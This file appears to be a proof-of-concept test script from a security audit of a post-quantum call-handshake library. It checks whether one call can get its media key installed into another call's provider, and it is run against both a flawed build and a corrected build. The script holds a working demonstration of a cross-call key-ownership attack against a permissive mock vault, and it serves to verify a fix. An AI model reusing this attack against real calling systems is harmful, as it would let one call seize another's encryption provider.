// Focused proof for SNT-012-01: can a compromised React Native realm get another live call's confirmed media key
// installed into a provider that belongs to that other call?
//
// Run it against BOTH builds with `--module-dir`:
//   * the rejected 0.12.0 candidate (audited `afa51bd`, package extracted from the immutable tarball), where the realm
//     names the provider id and the answer is VULNERABLE, exit 1; and
//   * the corrected build (`dist/`), where native creates and owns the provider and the answer is REFUSED, exit 0.
//
// `--module-dir` must be a directory containing `call/hosted.js`, `call/handshake.js`,
// `experimental/secret-ops.js` and `host/sentient-secret-host.js` for the build under test. The vault stand-in is
// deliberately PERMISSIVE at the native boundary (it honours a capability AND, as pre-0.12 native code did, a bare
// provider id), so the only thing under test is the host library's ownership decision.
//
// Usage: node tools/snt-012-01-cross-call-poc.mjs [--module-dir <dir>]
import { readFileSync } from "node:fs";
import { fileURLToPath, pathToFileURL } from "node:url";
import { resolve } from "node:path";
import vm from "node:vm";
import { randomBytes } from "node:crypto";
import { ed25519, x25519 } from "@noble/curves/ed25519.js";
import { ml_kem768 } from "@noble/post-quantum/ml-kem.js";
import { ml_dsa65 } from "@noble/post-quantum/ml-dsa.js";

const argv = process.argv.slice(2);
const moduleDir = resolve(argv.includes("--module-dir") ? argv[argv.indexOf("--module-dir") + 1] : fileURLToPath(new URL("../dist", import.meta.url)));
const load = (rel) => import(pathToFileURL(resolve(moduleDir, rel)).href);
const CH = await load("call/handshake.js");
const SO = await load("experimental/secret-ops.js");
const { HostedCallPqcHandshake } = await load("call/hosted.js");
const BUNDLE = readFileSync(resolve(moduleDir, "host/sentient-secret-host.js"), "utf8");
/** The corrected contract creates providers natively; the audited one registers a caller-supplied provider id. */
const CORRECTED = BUNDLE.includes("frameCreateProvider");

const b64 = (u) => Buffer.from(u).toString("base64");
const unb64 = (s) => new Uint8Array(Buffer.from(s, "base64"));
const hex = (u) => Buffer.from(u).toString("hex");
const PROVIDER_A = "0b8f2a52-4a8e-4c7b-9a51-2a4a1c9f3a01";
const PROVIDER_B = "0b8f2a52-4a8e-4c7b-9a51-2a4a1c9f3a02";

function permissiveVault() {
  const keys = new Map(), installed = [], reg = new Map(), byProv = new Map();
  let nativeSeq = 0;
  const size = (k) => (k === "mlkem768" ? 64 : 32);
  const pub = (k, s) => k === "x25519" ? x25519.getPublicKey(s) : k === "ed25519" ? ed25519.getPublicKey(s) : k === "mldsa65" ? ml_dsa65.keygen(s).publicKey : ml_kem768.keygen(s).publicKey;
  const put = (k, s) => { const h = hex(randomBytes(16)); keys.set(h, { k, s: Uint8Array.from(s) }); return { handle: h, publicKey: b64(pub(k, s)) }; };
  const get = (h) => { const x = keys.get(h); if (!x) throw Object.assign(new Error("h"), { code: "vault_handle" }); return x; };
  return {
    installed,
    call(op, a) {
      switch (op) {
        case "info": return { name: "permissive", storage: "os-protected", nativeAlgorithms: ["x25519", "ed25519", "mldsa65", "mlkem768"] };
        case "generate": return put(a[0], randomBytes(size(a[0])));
        case "importKey": return put(a[0], unb64(a[1]));
        case "publicKey": { const x = get(a[0]); return b64(pub(x.k, x.s)); }
        case "x25519": { const o = x25519.getSharedSecret(get(a[0]).s, unb64(a[1])); if (o.every((v) => v === 0)) throw Object.assign(new Error("low"), { code: "x25519_low_order" }); return b64(o); }
        case "sign": { const x = get(a[0]); const m = unb64(a[1]); return b64(x.k === "ed25519" ? ed25519.sign(m, x.s) : ml_dsa65.sign(m, ml_dsa65.keygen(x.s).secretKey)); }
        case "mlKemDecapsulate": return b64(ml_kem768.decapsulate(unb64(a[1]), ml_kem768.keygen(get(a[0]).s).secretKey));
        case "destroy": keys.delete(a[0]); return null;
        case "find": return null;
        // The audited native registration path: the caller names the provider.
        case "frameRegisterProvider": {
          if (a[0] == null || byProv.has(a[0])) return null;
          if (reg.size >= 16) return null;
          const c = `fprov:${hex(randomBytes(16))}`;
          reg.set(c, a[0]); byProv.set(a[0], c);
          return c;
        }
        // The corrected native creation path: native allocates the provider and owns it from birth.
        case "frameCreateProvider": {
          if (typeof a[0] !== "string" || !/^[0-9a-f]{16,64}$/.test(a[0])) return null;
          if (typeof a[1] !== "string" || !a[1] || (a[2] !== "caller" && a[2] !== "callee")) return null;
          if (reg.size >= 16) return null;
          nativeSeq += 1;
          const providerId = `native-${String(nativeSeq).padStart(8, "0")}`;
          const c = `fprov:${hex(randomBytes(16))}`;
          reg.set(c, providerId); byProv.set(providerId, c);
          return { providerId, capability: c };
        }
        case "frameReleaseProvider": { const p = reg.get(a[0]); if (!p) return false; reg.delete(a[0]); byProv.delete(p); return true; }
        case "frameInstallKey": {
          const key = unb64(a[2]);
          if (!Number.isInteger(a[1]) || a[1] < 0 || a[1] > 15 || key.length !== 32) return false;
          // Permissive native boundary: a capability OR a bare provider id (the pre-0.12 contract).
          const providerId = reg.get(a[0]) ?? (/^[A-Za-z0-9-]{8,64}$/.test(String(a[0])) ? a[0] : null);
          if (!providerId) return false;
          installed.push({ providerId, keyIndex: a[1], key: hex(key) });
          return true;
        }
        default: throw Object.assign(new Error("op"), { code: "vault_op" });
      }
    },
  };
}

function host(vault) {
  const counters = new Map();
  const sandbox = { console: { info: () => {}, log: () => {}, warn: () => {} }, __native: { random: (n) => b64(randomBytes(n)), vault: (op, j) => { try { return JSON.stringify({ result: vault.call(op, JSON.parse(j)) }); } catch (e) { return JSON.stringify({ error: e?.code || "vault_error" }); } } } };
  const ctx = vm.createContext(sandbox);
  vm.runInContext(BUNDLE, ctx);
  ctx.__sentientHostInit(JSON.stringify({ sealKey: b64(randomBytes(32)), vault: "sync" }));
  const transport = async (json) => {
    const req = JSON.parse(json);
    req.counters = Object.fromEntries((req.scopes || []).map((s) => [s, counters.get(s) ?? 0]));
    req.entropy = b64(randomBytes(32));
    return ctx.__sentientHostCall(JSON.stringify(req));
  };
  const ops = SO.hostSecretOps(transport, { commit: async (scopes) => { for (const { s, g } of scopes) counters.set(s, Math.max(counters.get(s) ?? 0, g)); } });
  return { ctx, ops, vault };
}

function identity({ vault, credentialId, userId }) {
  if (vault) {
    const ed = vault.call("generate", ["ed25519", `id:${credentialId}:ed`, false]);
    const ml = vault.call("generate", ["mldsa65", `id:${credentialId}:ml`, false]);
    const dk = CH.createSigningDeviceKeyId(credentialId);
    return { deviceKeyId: dk, local: { credentialId, deviceKeyId: dk, ed25519PrivateKey: new Uint8Array(0), ed25519PublicKey: unb64(ed.publicKey), mlDsaSeed: new Uint8Array(0), mlDsaSecretKey: new Uint8Array(0), mlDsaPublicKey: unb64(ml.publicKey), vault: { ed25519: `vault:${ed.handle}`, mlDsa: `vault:${ml.handle}` } }, bundle: { id: dk, user_id: userId, credential_id: credentialId, protocol_version: CH.CALL_PQC_PROTOCOL_VERSION, ed25519_public_key: ed.publicKey, ml_dsa_public_key: ml.publicKey, is_active: true, attestation_verified: false } };
  }
  const l = CH.signingIdentityFromSeeds(credentialId, randomBytes(32), randomBytes(32));
  return { deviceKeyId: l.deviceKeyId, local: l, bundle: { id: l.deviceKeyId, user_id: userId, credential_id: credentialId, protocol_version: CH.CALL_PQC_PROTOCOL_VERSION, ed25519_public_key: b64(l.ed25519PublicKey), ml_dsa_public_key: b64(l.mlDsaPublicKey), is_active: true, attestation_verified: false } };
}

async function openCall(h, { callId, tag }) {
  const callerId = identity({ credentialId: `${tag}-c`, userId: "alice" });
  const calleeId = identity({ vault: h.vault, credentialId: `${tag}-e`, userId: "bob" });
  const hosted = new HostedCallPqcHandshake({ ops: h.ops, role: "callee", callId, callerUserId: "alice", calleeUserId: "bob", localIdentity: calleeId.local, getPeerBundle: async (id) => (id === callerId.deviceKeyId ? callerId.bundle : null), expectPeer: (b) => b.user_id === "alice", localDtlsFingerprints: () => ["sha-256:AA"] });
  const direct = new CH.CallPqcHandshake({ role: "caller", callId, callerUserId: "alice", calleeUserId: "bob", localIdentity: callerId.local, getPeerBundle: async (id) => (id === calleeId.deviceKeyId ? calleeId.bundle : null), localDtlsFingerprints: () => ["sha-256:AA"] });
  const hello = await direct.buildHello();
  const accept = await hosted.handleHelloBuildAccept(hello);
  const confirm = await direct.handleAcceptBuildConfirm(accept);
  const confirmed = await hosted.handleConfirmBuildConfirmed(confirm);
  await direct.handleConfirmed(confirmed);
  return { hosted, grant: hosted.getResult(), directGrant: direct.getResult() };
}

const h = host(permissiveVault());
const A = await openCall(h, { callId: "call-a", tag: "a" });
const B = await openCall(h, { callId: "call-b", tag: "b" });
const attempt = async (label, fn) => {
  try {
    const value = await fn();
    return { label, ok: true, value };
  } catch (e) {
    return { label, ok: false, code: e?.code || e?.message };
  }
};

const bKey = hex(B.directGrant.mediaBaseKey);
const aKey = hex(A.directGrant.mediaBaseKey);

if (CORRECTED) {
  // Attacker-first, exactly as in the audited defect: call B acts before call A installs.
  const providerB = await B.grant.installMediaKey();
  const providerA = await A.grant.installMediaKey();
  // The strongest realm-side attempt that still exists: pass a provider id into the host install path.
  const aimed = await attempt("call B passes call A's provider id into the install path", () => B.grant.installMediaKey(providerA));
  const installedIn = (p) => h.vault.installed.filter((x) => x.providerId === p);
  const inA = installedIn(providerA);
  const inB = installedIn(providerB);
  const registerOpGone = !BUNDLE.includes("frameRegisterProvider");
  const seized = inA.some((x) => x.key === bKey) || inB.some((x) => x.key !== bKey);
  console.log(`  native provider for call A: ${providerA} (${inA.length} key)`);
  console.log(`  native provider for call B: ${providerB} (${inB.length} key), distinct: ${providerA !== providerB}`);
  console.log(`  ${aimed.ok ? "returned " : "refused  "}${aimed.label}${aimed.ok ? ` -> ${JSON.stringify(aimed.value)} (the same provider B already owns; it cannot nominate A's)` : ` (${aimed.code})`}`);
  console.log(`  host bundle still exposes frameRegisterProvider: ${!registerOpGone}`);
  if (seized || !registerOpGone) {
    console.log(`RESULT: VULNERABLE (corrected build) — call B's key reached a provider it does not own`);
    process.exitCode = 1;
  } else {
    console.log(`RESULT: REFUSED — call B's key (${bKey.slice(0, 16)}…) exists only in the provider native created for call B; call A's provider holds only call A's key (${aKey.slice(0, 16)}…); the ownership registration entry point no longer exists`);
    process.exitCode = 0;
  }
} else {
  // Audited contract: the React Native realm creates the providers and decides which belongs to which call.
  // Attacker-first - call B claims call A's provider BEFORE call A does anything.
  const seize = await attempt("call B registers call A's provider id for itself", () => B.grant.installMediaKey(PROVIDER_A));
  const afterSeize = h.vault.installed.at(-1);
  const rightful = await attempt("call A then registers its own provider id", () => A.grant.installMediaKey(PROVIDER_A));
  const afterRightful = h.vault.installed.at(-1);
  console.log(`  ${seize.ok ? "accepted" : "refused "}  ${seize.label}${seize.ok ? "" : ` (${seize.code})`}`);
  console.log(`  ${rightful.ok ? "accepted" : "refused "}  ${rightful.label}${rightful.ok ? "" : ` (${rightful.code})`}`);
  if (afterSeize && afterSeize.providerId === PROVIDER_A && afterSeize.key === bKey) {
    console.log(`RESULT: VULNERABLE — call B's media key (${bKey.slice(0, 16)}…) was installed into the provider call A created for its own media (${PROVIDER_A}); call A's own key (${aKey.slice(0, 16)}…) cannot be installed there${rightful.ok ? "" : ` (${rightful.code})`}, so the rightful call is locked out of its own provider`);
    process.exitCode = 1;
  } else if (afterRightful && afterRightful.providerId === PROVIDER_A && afterRightful.key === bKey) {
    console.log(`RESULT: VULNERABLE — call A's provider ${PROVIDER_A} holds call B's key (${bKey.slice(0, 16)}…)`);
    process.exitCode = 1;
  } else {
    console.log(`RESULT: REFUSED — call A's provider still holds only call A's key (${aKey.slice(0, 16)}…)`);
    process.exitCode = 0;
  }
}
